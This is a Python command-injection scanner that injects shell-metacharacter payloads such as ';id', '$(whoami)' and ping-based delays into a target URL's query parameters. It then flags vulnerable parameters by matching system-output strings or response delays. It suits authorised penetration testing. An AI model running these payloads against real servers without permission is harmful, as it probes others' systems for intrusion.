import requests
import sys
import json
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

TIMEOUT = 10

PAYLOADS = [
    ';id',
    ';whoami',
    '|id',
    '|whoami',
    '`whoami`',
    '`id`',
    '$(whoami)',
    '$(id)',
    '& whoami &',
    '& id &',
    '|| whoami',
    '|| id',
    '| dir',
    '; dir',
    '& ping -n 2 127.0.0.1 &',
    '| ping -n 2 127.0.0.1',
    '$(ping -n 2 127.0.0.1)',
    '`ping -n 2 127.0.0.1`',
    '; ping -n 3 127.0.0.1',
    '| ping -n 3 127.0.0.1',
    '& ping -n 3 127.0.0.1 &',
]

WINDOWS_INDICATORS = [
    'Volume in drive',
    'Directory of',
    'Microsoft Windows',
    'bootmgr',
    'Program Files',
    'Users\\',
    'Windows\\',
]

NIX_INDICATORS = [
    'uid=',
    'gid=',
    'root:x:',
    '/bin/',
    '/home/',
    '/etc/',
]

TIME_SENSITIVE_PAYLOADS = [
    ('; ping -n 3 127.0.0.1', 2),
    ('| ping -n 3 127.0.0.1', 2),
    ('$( ping -n 3 127.0.0.1 )', 2),
    ('& ping -n 3 127.0.0.1 &', 2),
]


def get_params(url):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    if not params:
        parsed = parsed._replace(query='cmd=test')
        return {'cmd': ['test']}, parsed
    return params, parsed


def inject(url, param, payload):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    params[param] = [payload]
    new_query = urlencode(params, doseq=True)
    new_url = urlunparse(parsed._replace(query=new_query))
    return new_url


def get_baseline(url):
    try:
        r = requests.get(url, timeout=TIMEOUT, allow_redirects=False)
        return r.text, r.elapsed.total_seconds()
    except requests.exceptions.RequestException:
        return '', 0


def test_payload(url, param, payload, baseline_len, baseline_time):
    test_url = inject(url, param, payload)
    results = {'payload': payload, 'time_diff': 0, 'output_reflected': False, 'indicators': []}

    try:
        start = requests.utils.default_user_agent()
        r = requests.get(test_url, timeout=max(TIMEOUT, 15), allow_redirects=False)
        elapsed = r.elapsed.total_seconds()
        results['time_diff'] = round(elapsed - baseline_time, 3)

        indicators = WINDOWS_INDICATORS + NIX_INDICATORS
        hits = [ind for ind in indicators if ind.lower() in r.text.lower()]
        if hits:
            results['output_reflected'] = True
            results['indicators'] = hits

        return results
    except requests.exceptions.Timeout:
        results['time_diff'] = 999
        return results
    except requests.exceptions.RequestException as e:
        results['error'] = str(e)
        return results


def scan_url(url):
    print('=' * 60)
    print('COMMAND INJECTION DETECTOR')
    print('=' * 60)
    print(f'Target: {url}')
    print()

    baseline_text, baseline_time = get_baseline(url)
    baseline_len = len(baseline_text)
    print(f'[*] Baseline response time: {baseline_time:.3f}s, length: {baseline_len}')
    print()

    params, _ = get_params(url)
    results = {
        'url': url,
        'baseline_time': baseline_time,
        'baseline_length': baseline_len,
        'confirmed': [],
        'time_based': [],
        'errors': [],
    }

    for param in params:
        print(f'[*] Testing parameter: {param}')
        for payload in PAYLOADS:
            r = test_payload(url, param, payload, baseline_len, baseline_time)
            is_time_sensitive = any(ts[0] == payload for ts in TIME_SENSITIVE_PAYLOADS)

            if r.get('output_reflected'):
                print(f'  [+] CONFIRMED via \'{param}\': {r["indicators"]}')
                print(f'      Payload: {payload[:60]}')
                results['confirmed'].append({
                    'parameter': param,
                    'payload': payload,
                    'indicators': r['indicators'],
                })
            elif r['time_diff'] >= 2 and is_time_sensitive:
                print(f'  [!] TIME-BASED via \'{param}\': +{r["time_diff"]}s')
                results['time_based'].append({
                    'parameter': param,
                    'payload': payload,
                    'time_diff': r['time_diff'],
                })
            elif r.get('error'):
                print(f'  [!] Error: {r["error"]}')

    print()
    if results['confirmed']:
        print(f'[+] Found {len(results["confirmed"])} confirmed command injections')
    elif results['time_based']:
        print(f'[!] Found {len(results["time_based"])} time-based indicators (may be blind injection)')
    else:
        print('[-] No command injection detected')

    print()
    print('=' * 60)
    print(json.dumps(results, indent=2))
    print('=' * 60)

    return results


def main():
    if len(sys.argv) < 2:
        print('Usage: python command_injection_detector.py <url>')
        sys.exit(1)
    url = sys.argv[1]
    scan_url(url)


if __name__ == '__main__':
    main()
